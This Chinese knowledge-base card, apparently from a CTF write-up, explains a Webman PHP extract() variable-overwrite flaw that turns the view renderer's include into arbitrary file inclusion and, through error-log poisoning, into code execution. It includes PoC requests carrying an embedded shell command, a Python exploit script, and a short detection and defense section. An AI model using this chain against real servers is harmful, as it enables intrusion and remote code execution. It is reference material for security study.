---
id: web-php-file-inclusion-framework-view-extract-template-path-override
title: PHP 框架视图渲染 extract($vars) 变量覆盖：JSON 参数覆盖 $__template_path__ 转任意包含，借 include 报错污染框架日志 getshell
type: scenario
domain: web
path: web/php/file-inclusion
technique: php-view-extract-vars-template-path-override-log-poison-include
tags:
- web
- php
- file-inclusion
- extract
- variable-overwrite
- log-poisoning
- webman
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1122
  verified_at: '2026-12-13T05:39:23+08:00'
  notes: 已对照原文核对；Webman Raw.php extract 覆盖 __template_path__、/proc cmdline 找 webroot、include 报错写 runtime 日志再包含三阶段 PoC 与原文 exp 一致，dedup 与 ThinkPHP32 卡为不同框架不同入口，无比赛名
url: /docs/web/php/file-inclusion/web-php-file-inclusion-framework-view-extract-template-path-override/
draft: false
kb_aliases:
- Webman view extract 变量覆盖
- $__template_path__ 覆盖包含
- 视图变量覆盖文件包含
- include 报错污染 runtime 日志
- /proc cmdline 找 webroot
---

## 一句话结论

PHP 框架的视图渲染函数若对控制器传入的变量数组执行 `extract($vars)`（默认 `EXTR_OVERWRITE`），而控制器又把用户 JSON 原样当作视图变量传入（如 Webman `view('index/view', $data)`），则提交 `{"name":"guest","__template_path__":"<任意路径>"}` 即可覆盖渲染函数内部的模板路径局部变量，把 `include` 变成任意文件包含；在无上传、无日志服务器可用时，把模板路径设为一段 `<?php ...?>` 代码使 include 失败，未转义的报错会写进框架 `runtime/logs/` 日志，再包含日志即可执行代码；站点绝对路径可用 `/proc/<pid>/cmdline` 中 `start_file=` 探测。

## 原理

- **extract 覆盖同名局部变量**：Webman 框架 `support/view/Raw.php` 的 `render(string $template, array $vars, ...)` 先按 `$template` 拼出 `$__template_path__`，随后执行 `extract((array)$request->_view_vars); extract($vars);`，最后 `include $__template_path__;`。`extract` 默认 `EXTR_OVERWRITE`，`$vars` 中的同名键会把 include 目标改写为攻击者指定的路径。
- **入口来自类型混乱的 JSON**：控制器 `json_decode($data, true)` 后只校验 `$data['name'] == 'guest'`（松散比较）就把整个数组传给 `view()`，数组的键完全可控——`name` 满足校验，多余的 `__template_path__` 被一并传入。
- **为什么报错日志能 getshell**：把模板路径设为 `<?php \`命令\`;?>` 字符串后，`include` 找不到该文件而失败，PHP/框架错误处理会把"`include(<?php ...?>): failed to open stream`"原文写入 `runtime/logs/webman-YYYY-MM-DD.log`（未 URL 编码）。之后把 `__template_path__` 指向该日志，PHP 把日志当模板解析，其中的 `<?php ?>` 片段被执行。
- **webroot 探测**：Webman 常以 `php start.php start` 启动，`/proc/<pid>/cmdline` 中含有 `start_file=<webroot>/start.php`。用变量覆盖包含 `/proc/<pid>/cmdline` 并遍历 pid，响应中出现 `start.php` 即可从 `start_file=` 后截出绝对路径——日志包含与写入公网可读文件都依赖这个绝对路径。

## 触发条件

- 控制器把用户可控数组（JSON/表单）作为 view 变量传入，或框架渲染层对 `$vars` 使用 `extract` 且未过滤 `__` 前缀键。
- 变量数组至少有一项能通过业务校验（如 `name == 'guest'`），其余键任意。
- Web 进程对 `runtime/logs/` 有写权限（默认即如此），且报错日志路径可预测（按日期命名）。
- 无文件上传/无 access.log 可读时也能利用；若已有上传点可直接包含上传文件，不需要日志。

## 利用步骤

1. 定位入口：如 `/index/testJson?data=...`，确认 `json_decode` 后的数组被整体传入 `view()`。
2. 验证覆盖：提交 `{"name":"guest","__template_path__":"/etc/passwd"}`，回显文件内容即变量覆盖成立。
3. 探 webroot：遍历 `/proc/1..300/cmdline`，响应含 `start.php` 时取 `start_file=` 后的路径并去掉尾部文件名参数，得到 `<webroot>`。
4. 埋代码：提交 `{"name":"guest","__template_path__":"<?php \`cat /flag*><webroot>/public/flag.txt\`;?>"}`，include 失败并返回 500，报错原文写入当日 `runtime/logs/webman-YYYY-MM-DD.log`。
5. 触发执行：提交 `{"name":"guest","__template_path__":"<webroot>/runtime/logs/webman-YYYY-MM-DD.log"}`，日志中的 PHP 被 include 执行（命令把 flag 写到 public 目录）。
6. 取文件：访问 `http://target/flag.txt`。

## PoC

关键请求（示意，路径与日期按现场替换）：

```text
GET /index/testJson?data={"name":"guest","__template_path__":"/proc/1/cmdline"}
GET /index/testJson?data={"name":"guest","__template_path__":"<?php `cat /flag*>/var/www/html/public/flag.txt`;?>"}
GET /index/testJson?data={"name":"guest","__template_path__":"/var/www/html/runtime/logs/webman-2024-11-13.log"}
GET /flag.txt
```

探测与串联脚本骨架：

```python
import requests, datetime

base = "http://target/"
def set_tpl(path):
    return requests.get(base + 'index/testJson', params={"data": '{"name":"guest","__template_path__":"%s"}' % path})

webroot = None
for pid in range(1, 300):
    r = set_tpl(f"/proc/{pid}/cmdline")
    if "start.php" in r.text:
        webroot = r.text.split("start_file=")[1][:-10]
        break

set_tpl("<?php `cat /flag*>" + webroot + "/public/flag.txt`;?>")   # 触发报错，写入日志
log = f"{webroot}/runtime/logs/webman-{datetime.date.today():%Y-%m-%d}.log"
set_tpl(log)                                                     # 包含日志执行代码
print(requests.get(base + "flag.txt").text)
```

## 变体与关联

- **同机制其他框架**：ThinkPHP 3.2 的 `assign($value)` → View::fetch → `File::load($_filename, $vars)` 同样用 `extract($vars, EXTR_OVERWRITE)` 覆盖 include 形参 `$_filename`，见 [[web-php-framework-thinkphp32-assign-filename-extract-overwrite-include]]。
- **日志污染家族**：访问日志写 webshell（[[web-php-file-inclusion-access-log-poisoning-webshell]]）、框架运行时日志（本卡）、PbootCMS require 日志包含（[[web-php-rce-pbootcms-require-avatar-upload-log-inclusion]]）；思路都是"把 PHP 代码写进进程可读文件，再让 include 读它"。
- **路径探测**：`/proc/<pid>/cmdline` 找启动脚本是包含类漏洞定位 webroot 的通用手段；同目录还有 `/proc/1/environ` 读环境变量（[[web-generic-file-inclusion-proc-1-environ-env-flag-read]]）。
- **边界**：`extract` 若用 `EXTR_SKIP` 或渲染前 `unset` 关键键则失效；日志路径若自定义或按大小轮转需调整；Windows 目标无 `/proc`，需换 phpinfo、报错路径等其他方式定位。

## 检测与防御

- **检测**：请求 JSON/表单中出现 `__template_path__`、`_filename`、`template` 等模板内部变量名；同一入口短时间内遍历 `/proc/*/cmdline`；`runtime/logs` 出现含 `<?php` 的报错行；模板包含后紧跟访问新生成文件。
- **防御**：控制器只把白名单字段传给视图，绝不把用户数组整体 `view()`；渲染层用 `extract($vars, EXTR_SKIP)` 并过滤 `__` 前缀键；关闭 display_errors、错误日志转义或写非 Web 根目录；设置 `open_basedir` 限制包含范围；日志目录与模板目录分离权限。
